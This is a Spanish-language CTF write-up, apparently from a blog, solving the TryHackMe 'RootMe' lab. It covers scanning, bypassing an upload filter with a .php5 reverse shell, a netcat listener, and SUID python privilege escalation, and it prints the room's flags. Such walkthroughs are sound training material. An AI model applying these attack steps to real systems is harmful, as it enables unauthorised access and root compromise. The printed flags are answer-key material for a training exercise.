---
layout: writeup
title: RootMe - TryHackMe
excerpt: "Para resolver RootMe se realizó un reconocimiento inicial identificando servicios SSH y HTTP. Durante la enumeración web se descubrieron directorios interesantes que permitieron subir archivos al servidor. Aprovechando una mala validación de extensiones, se logró ejecutar una reverse shell. Finalmente, se escalaron privilegios explotando permisos SUID en un binario de Python para obtener acceso como root."
date: 2026-04-11
classes: wide
header:
  teaser: /assets/images/thm-writeup-rootMe/rootMe_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - File Upload
  - RCE
  - Reverse Shell
  - SUID
---

![Logo Máquina RootMe](/assets/images/thm-writeup-rootMe/rootMe_logo.png)

Para resolver RootMe se realizó un reconocimiento inicial identificando servicios SSH y HTTP. Durante la enumeración web se descubrieron directorios interesantes que permitieron subir archivos al servidor. Aprovechando una mala validación de extensiones, se logró ejecutar una reverse shell. Finalmente, se escalaron privilegios explotando permisos `SUID` en un binario de Python para obtener acceso como `root`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-rootMe/scanPorts.png)

Como podemos ver, nos ha reportado dos puertos abiertos; el puerto 22 ***SSH*** y el puerto 80 servidor ***Apache***.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más. 

Primero, el puerto 22 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos credenciales válidas.

Luego, el puerto 80 HTTP está sirviendo un servidor Apache. Si accedemos mediante el navegador a dicho servicio, podemos ver una página llamada ***HackIt Home*** con un texto diciendo `root@rootme:~# Can you root me?`.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-rootMe/accesoServidorApache.png)

Para descubrir más sobre el sitio web, vamos a hacer descubrimientos de directorios/archivos en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -x txt,php,html -t 100 -r
```

![Gobuster servidor Apache](/assets/images/thm-writeup-rootMe/gobusterApache.png)

Nos ha reportado varios directorios, los más destacables son: `/uploads` y `/panel`. Si accedemos a `/uploads`, nos muestra los archivos subidos en el servidor.

```
http://<IP victima>/uploads
```

![Uploads Directorio Apache](/assets/images/thm-writeup-rootMe/uploadsDirectorioApache.png)

Si accedemos a `/panel`, nos muestra una página de subida de archivos.

```
http://<IP victima>/panel
```

![Panel Directorio Apache](/assets/images/thm-writeup-rootMe/panelDirectorioApache.png)

También, sabemos que el servidor interpreta ***PHP*** mediante la herramienta ***Wappalyzer***. Esto significa que podemos subir un archivo php para entablarnos una reverse shell hacia nuestra máquina atacante.

![Wappalyzer PHP](/assets/images/thm-writeup-rootMe/wappalyzerPHP.png)

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a intentar subir un archivo llamado `shell.php` al servidor web. Creamos dicho archivo para la reverse shell.

```bash
nano shell.php
```

![Archivo Reverse Shell](/assets/images/thm-writeup-rootMe/archivoReverseShell.png)

Al subir dicho archivo al servidor web, nos dice que no acepta archivo con extensión `.php`.

![Subida Reverse Shell](/assets/images/thm-writeup-rootMe/subidaReverseShell.png)

Para poder subir el archivo php y ejecutarlo, podemos probar si cambiando la extensión del archivo podemos subirlo, por ejemplo `shell.php5`.

```bash
mv shell.php shell.php5
```

![Extensión Reverse Shell](/assets/images/thm-writeup-rootMe/extensiónReverseShell.png)

Una vez modificada la extensión, vamos a subirlo al servidor web.

![Subida Nueva Extensión](/assets/images/thm-writeup-rootMe/subidaNuevaExtension.png)

Ahora, vamos a ponernos en escucha con la herramienta `netcat` en el puerto 4444.

```bash
rlwrap nc -lvnp 4444
```

![Netcat Escuchando](/assets/images/thm-writeup-rootMe/netcatEscuchando.png)

Después, nos dirigimos al directorio `/uploads/shell.php5` y ejecutamos dicho php.

```
http://<IP victima>/uploads/shell.php5
```

![Ejecución PHP5](/assets/images/thm-writeup-rootMe/ejecucionPHP5.png)

Al acceder al archivo, parece que se ha ejecutado correctamente y nos ha entablado una reverse shell hacia nuestra máquina atacante.

![Shell Usuario](/assets/images/thm-writeup-rootMe/shellUsuario.png)

Por último, podemos obtener la flag del usuario (`THM{y0u_g0t_a_sh3ll}`) que se encuentra en la ruta `/var/www`.

```bash
cat user.txt
```

![Flag User](/assets/images/thm-writeup-rootMe/flagUser.png)

## Post-explotación

Ahora que tenemos acceso a la máquina víctima, solo debemos de elevar privilegios hacia el usuario `root`. Analizando un poco más la máquina, podemos ver que tenemos permisos `SUID` para ejecutar `/usr/bin/python2.7` con el usuario `root`.

```bash
find / -perm -4000 -ls 2>/dev/null
```

![Find SUID](/assets/images/thm-writeup-rootMe/findSUID.png)

Investigando, podemos encontrar en la página de ***CTFOBins*** un payload para aprovechar dichos permisos en el binario de `python`.

```
https://gtfobins.org/
```

![Python CTFOBins](/assets/images/thm-writeup-rootMe/pythonCTFOBins.png)

Para obtener una shell de `root` mediante dicha vulnerabilidad, solo debemos de ejecutar dicho payload y nos proporcionará dicha shell.

```bash
python2.7 -c 'import os; os.execl("/bin/bash", "bash", "-p")'
```

![Shell Root](/assets/images/thm-writeup-rootMe/shellRoot.png)

Por último, podemos obtener la flag de root (`THM{pr1v1l3g3_3sc4l4t10n}`) del archivo `root.txt` en su directorio personal.

```bash
cat /root/root.txt
```

![Flag Root](/assets/images/thm-writeup-rootMe/flagRoot.png)

## Conclusión

En esta máquina se identificaron servicios SSH y un servidor web. Durante la enumeración se descubrieron directorios que permitían la subida de archivos al servidor, lo que llevó a la explotación mediante la carga de una reverse shell.

Tras obtener acceso al sistema, se identificaron permisos `SUID` en un binario de ***Python***, lo que permitió escalar privilegios a `root` utilizando técnicas conocidas. Finalmente, se logró el control total de la máquina.